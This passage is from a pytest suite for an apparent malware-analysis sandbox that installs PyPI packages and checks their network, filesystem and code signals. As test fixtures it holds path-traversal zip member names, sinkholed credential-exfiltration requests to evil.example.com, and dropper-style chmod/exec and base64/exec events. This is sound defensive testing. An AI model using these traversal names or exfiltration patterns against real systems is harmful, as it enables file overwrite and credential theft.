    with zipfile.ZipFile(evil_zip, "w") as zf:
        zf.writestr("../../../../tmp/pwned.txt", "pwned")
    dest = tmp_path / "extracted"
    with pytest.raises(ValueError, match="escapes extraction directory"):
        static_scan.extract_source_tree(evil_zip, dest)
    assert not (tmp_path.parent / "pwned.txt").exists()


def test_extract_source_tree_rejects_absolute_path_member(tmp_path: Path):
    evil_zip = tmp_path / "evil.whl"
    with zipfile.ZipFile(evil_zip, "w") as zf:
        zf.writestr("/etc/pwned.txt", "pwned")
    dest = tmp_path / "extracted"
    with pytest.raises(ValueError, match="escapes extraction directory"):
        static_scan.extract_source_tree(evil_zip, dest)


def test_extract_source_tree_allows_normal_zip(tmp_path: Path):
    normal_zip = tmp_path / "normal.whl"
    with zipfile.ZipFile(normal_zip, "w") as zf:
        zf.writestr("pkg/__init__.py", "")
        zf.writestr("pkg/mod.py", "x = 1\n")
    dest = tmp_path / "extracted"
    root = static_scan.extract_source_tree(normal_zip, dest)
    assert (root / "pkg" / "mod.py").read_text() == "x = 1\n"


def test_levenshtein_typosquat_distance():
    assert registry._levenshtein("cat", "cat") == 0
    assert registry._levenshtein("cat", "bat") == 1
    assert registry._levenshtein("kitten", "sitting") == 3


def test_typosquat_check_uses_cache(tmp_path: Path):
    (tmp_path / "top-pypi-packages.json").write_text(json.dumps({"rows": [{"project": "requests"}, {"project": "numpy"}]}))
    exact = registry.typosquat_check("requests", tmp_path)
    assert exact == {"status": "success", "exact_match_in_top_packages": True, "candidate": None, "distance": 0}
    near = registry.typosquat_check("reqeusts", tmp_path)
    assert near["status"] == "success" and near["candidate"] == "requests" and near["distance"] <= 2
    far = registry.typosquat_check("some-totally-unrelated-name", tmp_path)
    assert far["candidate"] is None


def _client_hello_with_sni(hostname: str) -> bytes:
    name = hostname.encode()
    server_name = bytes([0]) + struct.pack(">H", len(name)) + name
    server_name_list = struct.pack(">H", len(server_name)) + server_name
    extensions = struct.pack(">HH", 0x0000, len(server_name_list)) + server_name_list
    body = (b"\x00" * 2 + b"\x00" * 32 + bytes([0]) + struct.pack(">H", 2) + b"\x00\x2f" + bytes([1]) + b"\x00" + struct.pack(">H", len(extensions)) + extensions)
    handshake = bytes([1]) + struct.pack(">I", len(body))[1:] + body
    return bytes([0x16]) + b"\x03\x01" + struct.pack(">H", len(handshake)) + handshake


def test_parse_client_hello_sni():
    assert pcap_tls.parse_client_hello_sni(_client_hello_with_sni("evil.example.com")) == "evil.example.com"
    assert pcap_tls.parse_client_hello_sni(b"\x00garbage") is None
    assert pcap_tls.parse_client_hello_sni(b"") is None


def test_parse_client_hello_sni_rejects_snaplen_truncated_hostname():
    """tcpdump -s cuts every packet at settings.pcap_snaplen (512 by default), so a long
    ClientHello can end mid-hostname. Handing back the short remainder produces
    "pypi.or" records that are really a cut-off
    "pypi.org" -- a name no reader can tell from a genuine lookalike domain. Nothing is
    better than something wrong, so a partial name is refused rather than shortened."""
    full = _client_hello_with_sni("pypi.org")
    assert pcap_tls.parse_client_hello_sni(full) == "pypi.org"
    for cut in range(1, len("pypi.org") + 1):
        assert pcap_tls.parse_client_hello_sni(full[:-cut]) is None, f"accepted a hostname missing {cut} byte(s)"


def test_parse_client_hello_sni_accepts_hostname_ending_at_capture_boundary():
    """The boundary the guard must not overshoot: the hostname's last byte is also the
    capture's last byte. That is a complete name, not a truncated one."""
    payload = _client_hello_with_sni("exfil.example.com")
    assert payload.endswith(b"exfil.example.com")
    assert pcap_tls.parse_client_hello_sni(payload) == "exfil.example.com"


def test_build_network_iocs_joins_every_signal_on_one_destination():
    """The point of the array: four signals that each saw the same destination become one
    row that names it, instead of four counts that do not. Mirrors npm's
    TestBuildNetworkIOCsJoinsEverySignalOnOneDestination on the same input."""
    iocs = signals.build_network_iocs(
        dns_records=[
            {"kind": "query", "domain": "evil.example.com", "time": "2026-09-22T00:00:01Z"},
            {"kind": "reply", "domain": "evil.example.com", "address": "10.87.0.4", "time": "2026-09-22T00:00:01Z"},
        ],
        sni_records=[{"src": "10.87.0.2", "dst": "10.87.0.4", "src_port": 40000, "dst_port": 443, "sni": "evil.example.com"}],
        sinkholed=[{"time": "2026-09-22T00:00:03Z", "scheme": "https", "sni": "evil.example.com", "host": "evil.example.com",
                    "method": "POST", "path": "/collect", "body_sha256": "abc123", "exfil_pattern_hits": ["aws_credentials"]}],
        connect_targets=[],
        dns_answers={},
        infra=set(),
    )
    assert len(iocs) == 1
    ioc = iocs[0]
    assert ioc["type"] == "domain" and ioc["classification"] == "external"
    assert ioc["observed_via"] == ["dns_query", "sinkholed_request", "tls_sni"]
    assert ioc["ports"] == [443] and ioc["paths"] == ["/collect"] and ioc["methods"] == ["POST"]
    assert ioc["resolved_ips"] == ["10.87.0.4"]
    assert ioc["sensitive_pattern_hits"] == ["aws_credentials"]
    assert ioc["first_seen"] == "2026-09-22T00:00:01Z" and ioc["last_seen"] == "2026-09-22T00:00:03Z"
    # The sinkhole answered; the real host never did. Stated per row so a row lifted
    # out of the file on its own still says so.
    assert ioc["reached_real_destination"] is False


def test_build_network_iocs_does_not_count_dns_replies_as_attempts():
    """A reply is the resolver answering, not the package trying again. Counting it would
    make every resolved domain read as two attempts."""
    iocs = signals.build_network_iocs(
        dns_records=[
            {"kind": "query", "domain": "evil.example.com", "time": "2026-09-22T00:00:01Z"},
            {"kind": "reply", "domain": "evil.example.com", "address": "10.87.0.4", "time": "2026-09-22T00:00:01Z"},
            {"kind": "reply", "domain": "evil.example.com", "address": "10.87.0.5", "time": "2026-09-22T00:00:02Z"},
        ],
        sni_records=[], sinkholed=[], connect_targets=[], dns_answers={}, infra=set(),
    )
    assert iocs[0]["attempts"] == 1
    assert iocs[0]["resolved_ips"] == ["10.87.0.4", "10.87.0.5"]


def test_build_network_iocs_labels_registry_and_infrastructure_without_dropping_them():
    """pypi.org and this run's own sinkhole address are labelled, not removed: "the package
    talked to the index" is still worth seeing, and silently dropping rows makes the array
    impossible to audit against the logs it came from."""
    iocs = signals.build_network_iocs(
        dns_records=[{"kind": "query", "domain": "pypi.org", "time": "2026-09-22T00:00:01Z"}],
        sni_records=[], sinkholed=[],
        connect_targets=[
            {"ip": "10.87.0.1", "port": 53, "time": "2026-09-22T00:00:02Z"},
            {"ip": "45.9.12.7", "port": 8080, "time": "2026-09-22T00:00:03Z"},
        ],
        dns_answers={}, infra={"10.87.0.1"},
    )
    by_value = {i["value"]: i["classification"] for i in iocs}
    assert by_value == {"pypi.org": "registry", "10.87.0.1": "infrastructure", "45.9.12.7": "external"}
    assert [i["value"] for i in signals.external_iocs(iocs)] == ["45.9.12.7"]
    assert iocs[0]["classification"] == "external"  # external rows sort first
    # The index is the one destination the sinkhole lets out for real, so it is the one
    # row where this may be true. Reporting False would say the install never reached
    # PyPI, which is the opposite of the truth.
    assert {i["value"]: i["reached_real_destination"] for i in iocs} == {
        "pypi.org": True, "10.87.0.1": False, "45.9.12.7": False,
    }


def test_build_network_iocs_classifies_index_cdn_addresses():
    """Regression: the registry CDN answered many addresses,
    connect() hit every one, and all of them landed in the external list -- the install's
    own download drowning out the destinations the package chose. PyPI is behind a CDN
    too, so the same join is needed here."""
    iocs = signals.build_network_iocs(
        dns_records=[
            {"kind": "query", "domain": "pypi.org", "time": "2026-09-23T03:06:06Z"},
            {"kind": "reply", "domain": "pypi.org", "address": "151.101.0.223", "time": "2026-09-23T03:06:06Z"},
        ],
        sni_records=[], sinkholed=[],
        connect_targets=[
            {"ip": "151.101.0.223", "port": 443, "time": "2026-09-23T03:06:07Z"},
            {"ip": "203.0.113.77", "port": 8080, "time": "2026-09-23T03:06:08Z"},
        ],
        dns_answers={"files.pythonhosted.org": ["151.101.1.63"]},
        infra=set(),
    )
    by_value = {i["value"]: i["classification"] for i in iocs}
    assert by_value["151.101.0.223"] == "registry"
    assert by_value["203.0.113.77"] == "external"
    assert [i["value"] for i in signals.external_iocs(iocs)] == ["203.0.113.77"]
    # dns_answers is the other source of index addresses and must count the same way.
    iocs = signals.build_network_iocs(
        dns_records=[], sni_records=[], sinkholed=[],
        connect_targets=[{"ip": "151.101.1.63", "port": 443, "time": "2026-09-23T03:06:09Z"}],
        dns_answers={"files.pythonhosted.org": ["151.101.1.63"]}, infra=set(),
    )
    assert iocs[0]["classification"] == "registry"


def test_build_network_iocs_finds_plain_http_destination_from_host_header():
    """A plaintext request carries no SNI, so before `host` existed this destination
    appeared nowhere in the extracted signals -- only a bare path."""
    host = sinkhole.capture_host({"headers": {"hOsT": "evil.example.com:8080"}})
    assert host == "evil.example.com"
    iocs = signals.build_network_iocs(
        dns_records=[], sni_records=[],
        sinkholed=[{"time": "2026-09-22T00:00:04Z", "scheme": "http", "host": host, "method": "POST", "path": "/collect"}],
        connect_targets=[], dns_answers={}, infra=set(),
    )
    assert [i["value"] for i in iocs] == ["evil.example.com"]
    assert iocs[0]["schemes"] == ["http"]


def test_network_ioc_keys_match_the_npm_extractor():
    """Key set is a contract between two codebases that share no code -- npm's
    TestNetworkIOCJSONShape pins the identical list on the Go side."""
    iocs = signals.build_network_iocs(
        dns_records=[], sni_records=[], sinkholed=[],
        connect_targets=[{"ip": "45.9.12.7", "port": 8080, "time": "2026-09-22T00:00:01Z"}],
        dns_answers={}, infra=set(),
    )
    assert sorted(iocs[0]) == [
        "attempts", "body_sha256", "classification", "first_seen", "last_seen", "methods",
        "observed_via", "paths", "ports", "reached_real_destination", "resolved_ips",
        "schemes", "sensitive_pattern_hits", "type", "value",
    ]


def test_sni_record_keys_match_the_npm_extractor(tmp_path: Path):
    """The other half of npm's TestSNIRecordJSONKeysMatchPyPI. Both ecosystems fill the
    same network_signals.json array, so the key set is a contract between two codebases
    that share no code. npm's structs shipped untagged for a while and emitted
    "SNI"/"Src"/"DstPort" against PyPI's snake_case; pinning both sides is what keeps a
    consumer from needing to know which producer wrote the file."""
    path = tmp_path / "keys.pcap"
    _write_pcap(path, [_tcp_frame("10.87.0.2", "10.87.0.1", 40000, 443, _client_hello_with_sni("evil.example.com"))])
    records = pcap_tls.extract_sni_records(path)
    assert [sorted(r) for r in records] == [["dst", "dst_port", "sni", "src", "src_port"]]

    mismatches = pcap_tls.sni_mismatches(records, {"evil.example.com": ["93.184.216.34"]})
    assert [sorted(m) for m in mismatches] == [["dst", "dst_port", "resolved_ips", "sni", "src", "src_port"]]


def test_extract_sni_records_collapses_one_packet_seen_on_two_interfaces(tmp_path: Path):
    """With the sinkhole active the capture runs on `any`, so tcpdump stores each packet
    twice -- once on the container's veth, once on the bridge. Both copies are identical,
    including the source port. Counting them as two connections would double every
    host's count: the capture setup counting itself, not the package trying twice."""
    path = tmp_path / "any.pcap"
    frame = _tcp_frame("10.87.0.2", "10.87.0.1", 40000, 443, _client_hello_with_sni("webhook.site"))
    _write_pcap(path, [frame, frame])
    records = pcap_tls.extract_sni_records(path)
    assert len(records) == 1
    assert records[0]["sni"] == "webhook.site" and records[0]["src_port"] == 40000


def test_extract_sni_records_keeps_separate_connections_to_one_host(tmp_path: Path):
    """The other half of the same rule: two real TLS connections to the same host must
    survive deduplication. They differ by source port, which is why the port is part of the
    key -- and why it is emitted, so two rows to one host read as two connections."""
    path = tmp_path / "twice.pcap"
    hello = _client_hello_with_sni("webhook.site")
    _write_pcap(path, [
        _tcp_frame("10.87.0.2", "10.87.0.1", 40000, 443, hello),
        _tcp_frame("10.87.0.2", "10.87.0.1", 40001, 443, hello),
    ])
    records = pcap_tls.extract_sni_records(path)
    assert [r["src_port"] for r in records] == [40000, 40001]


def test_extract_sni_records_skips_truncated_hostname(tmp_path: Path):
    """End to end: a truncated ClientHello contributes no sni_records entry at all, so
    nothing downstream (sni_mismatches, domain_entropy, any destination list built from
    them) ever repeats the partial name as a real host."""
    whole = tmp_path / "whole.pcap"
    _write_pcap(whole, [_tcp_frame("172.30.0.3", "172.30.0.4", 40000, 443, _client_hello_with_sni("pypi.org"))])
    assert [r["sni"] for r in pcap_tls.extract_sni_records(whole)] == ["pypi.org"]

    cut = tmp_path / "cut.pcap"
    _write_pcap(cut, [_tcp_frame("172.30.0.3", "172.30.0.4", 40000, 443, _client_hello_with_sni("pypi.org")[:-1])])
    assert pcap_tls.extract_sni_records(cut) == []


def test_sni_mismatch_flags_unresolved_ip():
    records = [{"src": "172.17.0.2", "dst": "203.0.113.9", "dst_port": 443, "sni": "evil.example.com"}]
    answers = {"evil.example.com": ["198.51.100.1"]}
    mismatches = pcap_tls.sni_mismatches(records, answers)
    assert len(mismatches) == 1 and mismatches[0]["resolved_ips"] == ["198.51.100.1"]
    assert pcap_tls.sni_mismatches(records, {}) == []  # no DNS answer observed -> unverifiable, not a mismatch


def _dns_response_with_compressed_answer_name(domain: str, ip: str) -> bytes:
    """A DNS response whose answer RR name is a compression pointer back to
    the question's name -- how virtually every real DNS server actually
    encodes it (RFC 1035 4.1.4), unlike a hand-written test that spells the
    name out twice."""
    encoded_name = b"".join(bytes([len(part)]) + part.encode() for part in domain.split(".")) + b"\x00"
    header = struct.pack(">HHHHHH", 0x1234, 0x8180, 1, 1, 0, 0)  # QR=1, RA, RD; qd=1, an=1
    question = encoded_name + struct.pack(">HH", 1, 1)  # qtype=A, qclass=IN
    answer = b"\xc0\x0c" + struct.pack(">HHIH", 1, 1, 60, 4) + bytes(int(o) for o in ip.split("."))
    return header + question + answer


def _write_pcap(path: Path, frames: list[bytes]) -> None:
    header = struct.pack("<IHHIIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1)
    body = b"".join(struct.pack("<IIII", 0, 0, len(f), len(f)) + f for f in frames)
    path.write_bytes(header + body)


def _udp_frame(src_ip: str, dst_ip: str, src_port: int, dst_port: int, payload: bytes) -> bytes:
    udp = struct.pack(">HHH", src_port, dst_port, 8 + len(payload)) + b"\x00\x00" + payload
    ip_header = bytearray(20)
    ip_header[0] = 0x45
    struct.pack_into(">H", ip_header, 2, 20 + len(udp))
    ip_header[9] = 17
    ip_header[12:16] = bytes(int(o) for o in src_ip.split("."))
    ip_header[16:20] = bytes(int(o) for o in dst_ip.split("."))
    return b"\x00" * 12 + struct.pack(">H", 0x0800) + bytes(ip_header) + udp


def _tcp_frame(src_ip: str, dst_ip: str, src_port: int, dst_port: int, payload: bytes) -> bytes:
    tcp = struct.pack(">HHIIBBHHH", src_port, dst_port, 0, 0, 5 << 4, 0x18, 0, 0, 0) + payload
    ip_header = bytearray(20)
    ip_header[0] = 0x45
    struct.pack_into(">H", ip_header, 2, 20 + len(tcp))
    ip_header[9] = 6
    ip_header[12:16] = bytes(int(o) for o in src_ip.split("."))
    ip_header[16:20] = bytes(int(o) for o in dst_ip.split("."))
    return bytes(12) + struct.pack(">H", 0x0800) + bytes(ip_header) + tcp


def test_decode_dns_name_follows_compression_pointer_regression(tmp_path: Path):
    """Regression: the original implementation stopped at a compression pointer
    instead of following it, so a real (compressed) DNS answer's name decoded
    to "" and extract_dns_answers filed the resolved IP under the wrong
    (empty-string) key -- meaning sni_mismatches never actually matched real
    DNS traffic against SNI records, silently. Caught by actually building a
    realistic compressed-name response instead of only hand-written
    uncompressed test fixtures."""
    pcap_path = tmp_path / "network.pcap"
    frame = _udp_frame("172.30.0.1", "172.30.0.3", 53, 51000, _dns_response_with_compressed_answer_name("real-site.example.com", "10.0.0.1"))
    _write_pcap(pcap_path, [frame])
    answers = pcap_tls.extract_dns_answers(pcap_path)
    assert answers == {"real-site.example.com": ["10.0.0.1"]}


def test_chmod_then_exec_correlation():
    events = [
        {"timestamp": "2026-01-01T00:00:00+00:00", "source": "gvisor", "category": "file", "type": "file.chmod", "stage": "install", "pid": 1, "data": {"path": "/tmp/payload", "mode": "0o755"}},
        {"timestamp": "2026-01-01T00:00:01+00:00", "source": "gvisor", "category": "process", "type": "process.exec", "stage": "install", "pid": 2, "data": {"exe": "/tmp/payload", "argv": ""}},
    ]
    result = signals.build_process_signals(events)
    assert len(result["chmod_then_exec"]) == 1
    assert result["chmod_then_exec"][0]["path"] == "/tmp/payload"


def test_declared_vs_loaded_modules():
    events = [
        {"timestamp": "2026-01-01T00:00:00+00:00", "source": "instrumentation", "category": "code", "type": "code.import", "stage": "import", "pid": None, "data": {"module": "requests"}},
        {"timestamp": "2026-01-01T00:00:01+00:00", "source": "instrumentation", "category": "code", "type": "code.import", "stage": "import", "pid": None, "data": {"module": "sneaky_backdoor"}},
    ]
    result = signals.build_filesystem_signals({"created": [], "modified": [], "deleted": []}, events, "/workspace", declared_deps={"requests"})
    assert result["declared_vs_loaded_modules"]["loaded_undeclared"] == ["sneaky_backdoor"]


def test_exec_drop_chmod_detects_octal_mode():
    """Regression: file.chmod mode is an oct() string ('0o755') which never contains 'x' — a literal
    substring check on it always returned an empty exec_drop_chmod list regardless of real chmod+x events."""
    created = [{"path": "/workspace/payload.sh", "mode": "0o755", "size": 10, "hash": "x"}]
    events = [{"timestamp": "2026-01-01T00:00:00+00:00", "source": "gvisor", "category": "file", "type": "file.chmod", "stage": "install", "pid": 1, "data": {"path": "/workspace/payload.sh", "mode": "0o755"}}]
    result = signals.build_filesystem_signals({"created": created, "modified": [], "deleted": []}, events, "/workspace", declared_deps=set())
    assert result["exec_drop_chmod"] == created


def test_outside_package_dir_ignores_own_infra_but_flags_payload():
    """Regression: workspace_root used to be a container-side path ('/workspace/site') compared against
    host-side snapshot paths, and a blanket '/tmp/' fallback masked everything since the whole analysis
    workspace lives under /tmp — so a payload dropped next to site/ was never flagged."""
    created = [
        {"path": "/tmp/pypi-dast-abc/site/pkg/__init__.py", "mode": "0o644", "size": 1, "hash": "x"},
        {"path": "/tmp/pypi-dast-abc/network.pcap", "mode": "0o644", "size": 1, "hash": "x"},
        {"path": "/tmp/pypi-dast-abc/requests-2.31.0-py3-none-any.whl", "mode": "0o644", "size": 1, "hash": "x"},
        {"path": "/tmp/pypi-dast-abc/payload.sh", "mode": "0o755", "size": 1, "hash": "x"},
    ]
    result = signals.build_filesystem_signals({"created": created, "modified": [], "deleted": []}, [], "/tmp/pypi-dast-abc", declared_deps=set())
    assert result["outside_package_dir"] == []
    assert [e["path"] for e in result["outside_package_dir_observed"]] == ["/tmp/pypi-dast-abc/payload.sh"]


def test_sinkhole_scaffolding_is_not_an_outside_package_write():
    """The sinkhole CA pair, the generated resolv.conf and
    CPython's __pycache__ copy of our own sitecustomize.py are writes
    reported outside the package directory. That behavior is SUSPICIOUS-class, so our
    own scaffolding rolled every PyPI package up to MEDIUM and erased the gap between
    a benign package and a malicious one."""
    created = [
        {"path": "/tmp/pypi-dast-abc/mitm-ca.pem", "mode": "0o664", "size": 1, "hash": "x"},
        {"path": "/tmp/pypi-dast-abc/mitm-ca.key", "mode": "0o600", "size": 1, "hash": "x"},
        {"path": "/tmp/pypi-dast-abc/sinkhole-resolv.conf", "mode": "0o444", "size": 1, "hash": "x"},
        {"path": "/tmp/pypi-dast-abc/__pycache__/sitecustomize.cpython-312.pyc", "mode": "0o644", "size": 1, "hash": "x"},
        {"path": "/tmp/pypi-dast-abc/payload.sh", "mode": "0o755", "size": 1, "hash": "x"},
        # Only our own byte-compiled sitecustomize is excused, not the directory:
        # a payload dropped beside it must still be reported.
        {"path": "/tmp/pypi-dast-abc/__pycache__/payload.pyc", "mode": "0o644", "size": 1, "hash": "x"},
    ]
    result = signals.build_filesystem_signals({"created": created, "modified": [], "deleted": []}, [], "/tmp/pypi-dast-abc", declared_deps=set())
    assert [e["path"] for e in result["outside_package_dir_observed"]] == [
        "/tmp/pypi-dast-abc/payload.sh",
        "/tmp/pypi-dast-abc/__pycache__/payload.pyc",
    ]


def test_compile_hook_records_who_asked_for_the_compile(tmp_path):
    """Runs the real bootstrap in a real interpreter, because the caller frame is the
    whole point: without it CPython's own namedtuple machinery is indistinguishable
    from a package calling eval, and it outnumbers the package hundreds to one."""
    from . import instrumentation

    instrumentation.write_bootstrap(tmp_path)
    script = tmp_path / "driver.py"
    script.write_text(
        "import collections\n"
        "collections.namedtuple('Point', 'x y')\n"
        "compile('1 + 1', '<string>', 'eval')\n",
        encoding="utf-8",
    )
    env = {**os.environ, "PYTHONPATH": str(tmp_path), "DAST_WORKSPACE": str(tmp_path), "DAST_STAGE": "import"}
    subprocess.run([sys.executable, str(script)], env=env, check=True, capture_output=True, timeout=60)

    rows = [json.loads(line) for line in (tmp_path / instrumentation.CODE_LOG_NAME).read_text(encoding="utf-8").splitlines() if line.strip()]
    compiles = [r for r in rows if r.get("event") == "compile"]
    callers = {str(r.get("caller_file") or "").replace("\\", "/") for r in compiles}

    # The direct compile is attributed to the script that asked for it.
    assert any(c.endswith("/driver.py") for c in callers)
    # namedtuple's generated code is attributed to the stdlib, not to the script.
    assert any("/collections/" in c for c in callers)
    assert all(r.get("caller_line") for r in compiles if r.get("caller_file"))
    # A caller that could not be resolved stays missing rather than becoming the
    # string "None", which no downstream filter would recognize as unattributed.
    assert all(r.get("caller_file") != "None" for r in compiles)

    # End to end: the same rows through the host-side filter keep the script's
    # compile and drop the interpreter's, without either side guessing at path
    # layout -- the bootstrap reports where its own stdlib lives.
    events = [
        {"timestamp": "2026-01-01T00:00:00+00:00", "source": "instrumentation", "category": "code",
         "type": f"code.{row.get('event')}", "stage": "import", "pid": None, "data": row}
        for row in rows
    ]
    code = signals.build_code_signals(events, declared_deps=set(), package_roots=(str(tmp_path),))
    kept = {str(c.get("caller_file") or "").replace("\\", "/") for c in code["eval_exec_calls"]}
    assert any(c.endswith("/driver.py") for c in kept)
    assert not any("/collections/" in c for c in kept)
    assert code["runtime_internal_compiles_excluded"] >= 1


def test_runtime_internal_compiles_are_separated_from_the_package():
    """Compile events made by CPython itself are not the package's."""
    def compile_event(caller):
        return {"timestamp": "2026-01-01T00:00:00+00:00", "source": "instrumentation", "category": "code",
                "type": "code.compile", "stage": "install", "pid": None,
                "data": {"filename": "<string>", "source_head": "lambda _cls: ...", "caller_file": caller, "caller_line": 12}}

    events = [
        compile_event("/usr/local/lib/python3.12/collections/__init__.py"),   # namedtuple
        compile_event("/usr/local/lib/python3.12/site-packages/pip/_internal/x.py"),
        compile_event("/tmp/pip-build-env-abc/overlay/lib/python3.12/site-packages/setuptools/x.py"),
        compile_event("/workspace/sitecustomize.py"),                          # ours
        compile_event("/tmp/pip-install-xyz/evilpkg/setup.py"),                # the package
        compile_event("/workspace/site/evilpkg/__init__.py"),                  # the package
        compile_event(None),                                                   # attribution failed
    ]
    code = signals.build_code_signals(events, declared_deps=set(), package_name="evilpkg")

    kept = [c["caller_file"] for c in code["eval_exec_calls"]]
    assert kept == ["/tmp/pip-install-xyz/evilpkg/setup.py", "/workspace/site/evilpkg/__init__.py"]
    assert code["unattributed_compiles"] == 1
    assert code["runtime_internal_compiles_excluded"] == 4


def _write_event(path, pid, stage="install"):
    return {"timestamp": "2026-01-01T00:00:00+00:00", "source": "gvisor", "category": "filesystem",
            "type": "file.write_outside_site", "stage": stage, "pid": pid, "data": {"path": path}}


def _harness_exec(pid, stage="install"):
    return {"timestamp": "2026-01-01T00:00:00+00:00", "source": "gvisor", "category": "process",
            "type": "process.exec", "stage": stage, "pid": pid,
            "data": {"comm": "python", "argv": ["python", "-m", "pip", "install"], "harness": True}}


def _package_exec(pid, stage="install"):
    return {"timestamp": "2026-01-01T00:00:00+00:00", "source": "gvisor", "category": "process",
            "type": "process.exec", "stage": stage, "pid": pid,
            "data": {"exe": "/bin/sh", "argv": ["sh", "/workspace/_src/evil/setup.sh"],
                     "cwd": "/workspace/_src/evil"}}


def test_harness_process_writes_are_excluded_but_its_children_are_not():
    """The PID DAST launched is pip; a package's install-time payload runs in a
    child with its own PID. In smoke sweeps, pip's own
    temp files were reported as package writes on every run, benign or not.

    Matching the acting PID exactly is what keeps the exclusion from swallowing
    the child, which is where an install-time payload actually runs."""
    events = [
        _harness_exec(3),
        _package_exec(7),
        _write_event("/tmp/pip-temp-file", 3),      # pip itself
        _write_event("/tmp/payload.sh", 7),          # a child pip spawned
    ]
    result = signals.build_filesystem_signals(
        {"created": [], "modified": [], "deleted": []}, events, "/tmp/pypi-dast-abc", declared_deps=set())
    assert [e["path"] for e in result["outside_package_dir"]] == ["/tmp/payload.sh"]


def test_fallback_root_is_an_install_destination_not_an_outside_write():
    """run_setup_install_fallback passes `--root /workspace/fallback-root`, so what
    lands there is the package being installed where we told it to -- the same
    status as site/. A drop *beside* that directory is still reported."""
    created = [
        {"path": "/tmp/pypi-dast-abc/fallback-root/usr/local/lib/python3.12/site-packages/main.py",
         "mode": "0o644", "size": 1, "hash": "x"},
        {"path": "/tmp/pypi-dast-abc/fallback-rooted-payload.sh", "mode": "0o755", "size": 1, "hash": "x"},
    ]
    result = signals.build_filesystem_signals(
        {"created": created, "modified": [], "deleted": []}, [], "/tmp/pypi-dast-abc", declared_deps=set())
    assert [e["path"] for e in result["outside_package_dir_observed"]] == [
        "/tmp/pypi-dast-abc/fallback-rooted-payload.sh"]


def test_call_sweep_probe_files_are_ours_but_a_lookalike_is_not():
    """The call sweep creates these to hand a callable something to open; npm's
    extractor skips the same prefix. The match is on the prefix we control, so a
    package cannot claim the exemption with a path of its own choosing."""
    events = [
        _package_exec(9, stage="call_sweep"),
        _write_event("/tmp/.dast-probe-54", 9, stage="call_sweep"),
        _write_event("/home/user/.dast-probe-54", 9, stage="call_sweep"),
    ]
    result = signals.build_filesystem_signals(
        {"created": [], "modified": [], "deleted": []}, events, "/tmp/pypi-dast-abc", declared_deps=set())
    assert [e["path"] for e in result["outside_package_dir"]] == ["/home/user/.dast-probe-54"]


def test_pep517_hook_comms_are_excluded_only_in_their_own_shape():
    """pip talks to a build backend through a mkdtemp directory holding
    input.json and output.json. That backend child also runs the package's
    setup.py, so the exclusion is tied to the protocol's filenames under a
    mkdtemp-shaped parent instead of to the process."""
    events = [
        _package_exec(6, stage="build"),
        _write_event("/tmp/tmpqvz3dcb7/output.json", 6, stage="build"),
        _write_event("/tmp/tmpqvz3dcb7/input.json", 6, stage="build"),
        # Same names, a directory the package chose: still the package's write.
        _write_event("/tmp/payload/output.json", 6, stage="build"),
        _write_event("/tmp/tmpqvz3dcb7/evil.py", 6, stage="build"),
    ]
    result = signals.build_filesystem_signals(
        {"created": [], "modified": [], "deleted": []}, events, "/tmp/pypi-dast-abc", declared_deps=set())
    assert sorted(e["path"] for e in result["outside_package_dir"]) == [
        "/tmp/payload/output.json", "/tmp/tmpqvz3dcb7/evil.py"]


def test_interpreter_bytecode_cache_is_not_a_package_write():
    """Most writes reported outside the package directory are CPython caching its
    own stdlib as it imported it. Shadowing a stdlib *source* file is a real attack and stays."""
    runtime_paths = {"timestamp": "2026-01-01T00:00:00+00:00", "source": "instrumentation", "category": "code",
                     "type": "code.runtime_paths", "stage": "install", "pid": None,
                     "data": {"stdlib": "/usr/local/lib/python3.12"}}
    created = [
        {"path": "/usr/local/lib/python3.12/encodings/__pycache__/utf_8.cpython-312.pyc", "mode": "0o644", "size": 1, "hash": "x"},
        # gVisor sees the atomic-rename temp name too.
        {"path": "/usr/local/lib/python3.12/encodings/__pycache__/aliases.cpython-312.pyc.139337951285232", "mode": "0o644", "size": 1, "hash": "x"},
        {"path": "/usr/local/lib/python3.12/socket.py", "mode": "0o644", "size": 1, "hash": "x"},
    ]
    result = signals.build_filesystem_signals(
        {"created": created, "modified": [], "deleted": []}, [runtime_paths], "/tmp/pypi-dast-abc", declared_deps=set())
    assert result["outside_package_dir"] == []
    assert [e["path"] for e in result["outside_package_dir_observed"]] == ["/usr/local/lib/python3.12/socket.py"]


def test_sweep_scaffolding_is_not_a_package_write_under_either_name():
    """The import/file/call sweeps stream their own results into the workspace.

    The snapshot reports the host path and the syscall trace the container's
    mount of the same file. Matching only the host path
    left `_import-sweep.jsonl` reported as a package write on every run."""
    from . import runner_source

    trace_write = {"timestamp": "2026-01-01T00:00:00+00:00", "source": "gvisor", "category": "filesystem",
                   "type": "file.write_outside_site", "stage": "import_sweep", "pid": 4,
                   "data": {"path": "/workspace/" + runner_source.IMPORT_SWEEP_LOG_NAME}}
    payload_write = {"timestamp": "2026-01-01T00:00:01+00:00", "source": "gvisor", "category": "filesystem",
                     "type": "file.write_outside_site", "stage": "import_sweep", "pid": 4,
                     "data": {"path": "/workspace/payload.sh"}}
    result = signals.build_filesystem_signals(
        {"created": [], "modified": [], "deleted": []}, [trace_write, payload_write],
        "/tmp/pypi-dast-abc", declared_deps=set())
    assert result["outside_package_dir"] == []
    assert result["outside_package_dir_by_owner"]["unknown"] == 1

    created = [
        {"path": f"/tmp/pypi-dast-abc/{name}", "mode": "0o644", "size": 1, "hash": "x"}
        for name in (runner_source.IMPORT_SWEEP_LOG_NAME, runner_source.CALL_SWEEP_SCRIPT_NAME,
                     runner_source.CALL_SWEEP_RESULTS_NAME, runner_source.FILE_SWEEP_TARGETS_NAME)
    ] + [{"path": "/tmp/pypi-dast-abc/payload.sh", "mode": "0o755", "size": 1, "hash": "x"}]
    result = signals.build_filesystem_signals(
        {"created": created, "modified": [], "deleted": []}, [], "/tmp/pypi-dast-abc", declared_deps=set())
    assert [e["path"] for e in result["outside_package_dir_observed"]] == ["/tmp/pypi-dast-abc/payload.sh"]


def _code_event(kind, stage, seconds, **data):
    return {"timestamp": f"2026-01-01T00:00:{seconds:02d}+00:00", "source": "instrumentation",
            "category": "code", "type": f"code.{kind}", "stage": stage, "pid": None, "data": data}


def test_base64_then_exec_requires_the_same_file_to_decode_and_run():
    """The old stage-wide rule fired on more benign packages than malicious
    ones, and most benign packages that reached HIGH reached it on this rule
    alone. A stage is tens of
    seconds of hundreds of operations, so two unrelated files satisfied it."""
    dropper = [
        _code_event("import", "install", 1, module="base64", caller_file="/workspace/site/evil/__init__.py"),
        _code_event("compile", "install", 2, filename="<string>", source_head="b'import os'",
                    caller_file="/workspace/site/evil/__init__.py"),
    ]
